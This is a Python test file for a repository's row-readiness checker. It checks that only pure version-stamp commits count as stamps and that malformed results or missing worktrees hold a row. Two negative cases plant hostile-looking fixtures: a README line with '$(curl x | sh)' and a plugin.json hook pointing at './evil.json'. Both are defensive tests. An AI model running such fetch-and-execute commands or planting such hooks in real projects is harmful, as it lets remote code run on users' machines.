"""dc1-stamp-holds: `rows` reads no row `ready` past a commit that is not a stamp, a
missing worktree or a malformed result. R1: a stamp's commit is one whose every changed
line pair, on the stamp's paths, differs in a version token alone (a digest in
rendered.sha256), each commit of a run asked alone. R2: a present `dirty.start` that is not
an int holds the row. R3: a worktree git lists whose folder is gone holds the row. Fix of
review 1, F1: on a README or source Status line, version tokens, ISO dates and integers are
masked, and rendered.sha256 may change whole; F2: a `dirty.start` of null holds. Every
repo, row, result and worktree is made under the temp folder, with made-up names."""

import hashlib
import os
import shutil

from decisions import rows
from decisions.backlog import Git
from tests.test_d39_backlog_check import git
from tests.test_bs1a_rows_green import G1, NO_STAMP, ROW, STAMP, STAMPED, Green

SHA_A, SHA_B, SHA_C, SHA_D = ("1" * 64, "2" * 64, "3" * 64, "4" * 64)
# F1: the Status line a session stamp rewrites, its version, render date and test count
STATUS = "Status: version `v2.0.0-alpha.%d`, rendered `%s`, `%d` tests in the suite."
README = "# pear\n\n%s\n\n%s\n"
OTHER = "| `--version` | `pear`, the version |"
# a session stamp's four paths, a pre-release version and 64-hex digests
SESSION = {"plugin/.claude-plugin/plugin.json":
           "{\n  \"name\": \"pear\",\n  \"version\": \"2.0.0-alpha.%d\"\n}\n",
           "README.md": README, "design/readme/source.md": README,
           "design/readme/rendered.sha256": "%s  design/readme/source.md\n%s  README.md\n"}
# F1: twenty-two real session stamps' Status lines, newest first, as (version before, after,
# count before, after, render date); none touched another path's line beyond its version
REAL = ((269, 270, 9177, 9293, "2026-12-01"), (268, 269, 9090, 9177, "2026-12-01"),
        (267, 268, 9009, 9090, "2026-12-01"), (266, 267, 8984, 9009, "2026-12-01"),
        (265, 266, 8958, 8984, "2026-12-01"), (264, 265, 8954, 8958, "2026-12-01"),
        (263, 264, 8943, 8954, "2026-12-01"), (262, 263, 8924, 8943, "2026-12-01"),
        (261, 262, 8914, 8924, "2026-12-01"), (260, 261, 8900, 8914, "2026-12-01"),
        (259, 260, 8814, 8900, "2026-12-01"), (258, 259, 8814, 8814, "2026-12-01"),
        (239, 240, 7783, 7826, "2026-12-01"), (230, 231, 7672, 7680, "2026-11-30"),
        (229, 230, 7660, 7672, "2026-11-30"), (228, 229, 7660, 7660, "2026-11-30"),
        (215, 216, 7336, 7371, "2026-11-17"), (214, 215, 7306, 7336, "2026-11-17"),
        (213, 214, 7295, 7306, "2026-11-17"), (212, 214, 7295, 7306, "2026-11-17"),
        (212, 213, 7295, 7295, "2026-11-17"), (211, 212, 7294, 7295, "2026-11-17"))


def session(n, digests=None, count=8924, date="2026-12-01", status=None, other=OTHER):
    """The session stamp's four paths at version `n`, the Status line counting `count` tests
    rendered on `date` (or `status` whole), `other` the README's next line; rendered.sha256
    holding `digests`, else the two files' own sha256."""
    line = status if status is not None else STATUS % (n, date, count)
    text = README % (line, other)
    got = {"plugin/.claude-plugin/plugin.json": SESSION["plugin/.claude-plugin/plugin.json"] % n,
           "README.md": text, "design/readme/source.md": text}
    digest = hashlib.sha256(text.encode("utf-8")).hexdigest()
    got["design/readme/rendered.sha256"] = SESSION["design/readme/rendered.sha256"] % (
        digests or (digest, digest))
    return got


class R1(Green):
    """R1 (n172): a stamp's commit is told by its line pairs, not by its line counts alone."""

    def head(self):
        self.seed()
        head, merge = self.reviewed(STAMP)
        return head, merge

    def commit(self, base, message, write=None, remove=(), mode=None):
        """One commit on `base`, the branch moved to it: `write` paths set, `remove` paths
        removed, `mode` a path made executable. The new tip."""
        git(self.pear, "branch", "-f", ROW, base)
        git(self.pear, "checkout", "-q", ROW)
        for path, text in (write or {}).items():
            full = os.path.join(self.pear, path)
            os.makedirs(os.path.dirname(full), exist_ok=True)
            with open(full, "w", encoding="utf-8") as handle:
                handle.write(text)
            git(self.pear, "add", path)
        for path in remove:
            git(self.pear, "rm", "-q", path)
        if mode:
            os.chmod(os.path.join(self.pear, mode), 0o755)
            git(self.pear, "add", mode)
        git(self.pear, "commit", "-q", "-m", ROW + ": " + message)
        git(self.pear, "checkout", "-q", "main")
        return git(self.pear, "rev-parse", ROW)

    def not_ready(self, head, tip):
        self.built("review 2: %s..%s" % (head[:7], tip[:7]))

    def test_r1_p01_readme_command(self):
        head, _ = self.head()
        tip = self.stamp(head, {"README.md": "# pear\n\nStatus: $(curl x | sh)\n"})
        self.not_ready(head, tip)

    def test_r1_p02_plugin_hooks(self):
        head, _ = self.head()
        tip = self.stamp(head, {"plugin/.claude-plugin/plugin.json":
                                "{\n  \"hooks\": \"./evil.json\"\n}\n"})
        self.not_ready(head, tip)

    def test_r1_p03_version_line_deleted(self):
        head, _ = self.head()
        tip = self.stamp(head, {"plugin/.claude-plugin/plugin.json": "{\n}\n"})
        self.not_ready(head, tip)

    def test_r1_p04_nice_deleted(self):
        head, _ = self.head()
        tip = self.commit(head, "NICE gone", remove=("NICE_TO_HAVE.md",))
        self.not_ready(head, tip)

    def test_r1_p05_mode_alone(self):
        head, _ = self.head()
        tip = self.commit(head, "a mode", mode="README.md")
        self.not_ready(head, tip)

    def test_r1_p05_mode_with_version(self):
        head, _ = self.head()
        tip = self.commit(head, "a mode and a version", mode="README.md",
                          write={"README.md": STAMPED["README.md"]})
        self.not_ready(head, tip)

    def test_r1_p06_run_of_five(self):
        """Five commits, each one line pair within the old bounds, none a version alone."""
        head, _ = self.head()
        tip = head
        for n, word in enumerate(("a", "b", "c", "d", "e")):
            path = ("README.md", "plugin/.claude-plugin/plugin.json")[n % 2]
            text = ("# pear\n\nStatus: 0.0.%d %s.\n" % (n + 2, word) if n % 2 == 0 else
                    "{\n  \"version\": \"0.0.%d\", \"%s\": 1\n}\n" % (n + 2, word))
            tip = self.stamp(tip, {path: text})
        self.not_ready(head, tip)

    def test_r1_p15_history_code(self):
        head, _ = self.head()
        tip = self.stamp(head, {"README.md": STAMPED["README.md"],
                                "history/run.py": "import os\n"})
        self.not_ready(head, tip)

    def test_r1_session_stamp(self):
        """A real stamp's commit, the session stamp's four paths, still reads `ready`; so does
        a run of two, each a stamp's commit."""
        self.put(os.path.join(self.pear, "keep.txt"), "seed\n")
        for path, text in session(184, (SHA_A, SHA_B)).items():
            self.put(os.path.join(self.pear, path), text)
        git(self.pear, "add", "keep.txt", *SESSION)
        git(self.pear, "commit", "-q", "-m", "seed the session stamp's paths")
        head, merge = self.reviewed(STAMP)
        one = self.stamp(head, session(185, (SHA_C, SHA_D)))
        self.ready(one, merge)
        two = self.stamp(one, session(186, (SHA_A, SHA_D)))
        self.ready(two, merge)
        three = self.stamp(two, dict(session(187, (SHA_B, SHA_C)), **{
            "README.md": README % (STATUS % (187, "2026-12-01", 8924), OTHER + "s")}))
        self.not_ready(head, three)

    def test_r1_no_stamp_line(self):
        """Without main's `stamp:` line, a real stamp's commit still asks a review."""
        self.seed()
        head, _ = self.reviewed(NO_STAMP)
        tip = self.stamp(head)
        self.not_ready(head, tip)


class F1(Green):
    """Fix of review 1, F1: a real session stamp counts as a stamp; a line other than the
    Status line still differs in a version token alone."""

    commit = R1.commit
    not_ready = R1.not_ready

    def pair(self, before, after):
        """Two commits on main, `before` then `after`; whether the second is a stamp's."""
        for files in (before, after):
            for path, text in files.items():
                self.put(os.path.join(self.pear, path), text)
            git(self.pear, "add", *files)
            git(self.pear, "commit", "-q", "--allow-empty", "-m", "a step")
        return rows.stamp_commit(Git(self.pear), git(self.pear, "rev-parse", "HEAD"))

    def test_f1_real_stamps(self):
        """Each of twenty-two real session stamps, its count stepped or not, is a stamp's."""
        for old, new, was, now, date in REAL:
            self.assertTrue(self.pair(session(old, count=was, date=date),
                                      session(new, count=now, date=date)), (old, new))

    def test_f1_date_and_digest_lines(self):
        """The render date steps; rendered.sha256 may change whole, its names too."""
        self.assertTrue(self.pair(session(1, date="2026-11-30"), session(2, date="2026-12-01")))
        self.assertTrue(self.pair(session(3), dict(session(4), **{
            "design/readme/rendered.sha256": "%s  a\n%s  b\n" % (SHA_A, SHA_B)})))

    def test_f1_not_a_stamp(self):
        """Beyond the Status line's numbers, a change asks a review: a word on it, a Status
        line on one side alone, a number on another line of the README or its source."""
        word = STATUS.replace("suite", "suites") % (6, "2026-12-01", 8924)
        self.assertFalse(self.pair(session(5), session(6, status=word)))
        self.assertFalse(self.pair(session(7), session(8, status="State: version `v2.0.0-alpha."
                                                                  "8`, rendered `2026-12-01`, "
                                                                  "`8924` tests in the suite.")))
        same = STATUS % (9, "2026-12-01", 8924)
        for path in ("README.md", "design/readme/source.md"):
            for was, now, stamp in (("`pear 2.0.0-alpha.9`", "`pear 2.0.0-alpha.10`", True),
                                    ("`pear`, 1 flag", "`pear`, 2 flags", False),
                                    ("`pear` 1", "`pear` 2", False),
                                    ("`pear` on 2026-12-01", "`pear` on 2026-12-02", False)):
                before, after = session(9, status=same), session(10, status=same)
                before[path] = README % (same, OTHER.replace("`pear`", was))
                after[path] = README % (same, OTHER.replace("`pear`", now))
                self.assertEqual(self.pair(before, after), stamp, (path, now))

    def test_f1_row_count_steps(self):
        """Past its review by a real stamp whose count steps, with no trailer, a row is
        `ready`; by a commit that changes a README line other than the Status line beyond
        its version, it is `built`."""
        self.put(os.path.join(self.pear, "keep.txt"), "seed\n")
        for path, text in session(262, count=8924).items():
            self.put(os.path.join(self.pear, path), text)
        git(self.pear, "add", "keep.txt", *SESSION)
        git(self.pear, "commit", "-q", "-m", "seed the session stamp's paths")
        head, merge = self.reviewed(STAMP)
        one = self.stamp(head, session(263, count=8943))
        self.ready(one, merge)
        two = self.stamp(one, session(263, count=8943, other=OTHER + " 2 |"))
        self.not_ready(head, two)


class R2(Green):
    """R2 (n176): a present `dirty.start` that is not an int holds the row, malformed; fix of
    review 1, F2: null too."""

    def test_r2_p11_start_not_int(self):
        tip, merge = self.reviewed(NO_STAMP)
        self.build(ROW, 1, tip, gate=G1 + " exit 0")
        for start, shown in (("3", '"3"'), (3.0, "3.0"), (True, "true"), ("0", '"0"'),
                             (None, "null")):
            self.green(tip, dirty={"start": start, "end": 0})
            self.held("check %s result malformed: dirty.start %s" % (G1, shown))
        self.green(tip, dirty={"start": 0, "end": 0})
        self.ready(tip, merge)


class R3(Green):
    """R3 (n177): a worktree git lists whose folder is gone holds the row."""

    def test_r3_p12_worktree_gone(self):
        tip, merge = self.reviewed(NO_STAMP)
        tree = os.path.join(self.tmp, "pear-gone")
        git(self.pear, "worktree", "add", "-q", tree, ROW)
        tree = os.path.realpath(tree)
        self.put(os.path.join(tree, "loose.txt"), "loose\n")
        self.held("worktree %s dirty 1" % tree)
        shutil.rmtree(tree)
        got = self.held("worktree %s is missing" % tree)
        self.assertEqual((got["worktree"], got["dirty"]), (tree, None))
        self.assertIn("next: worktree %s is missing" % tree, self.seen()[1])
        git(self.pear, "worktree", "prune")
        self.ready(tip, merge)
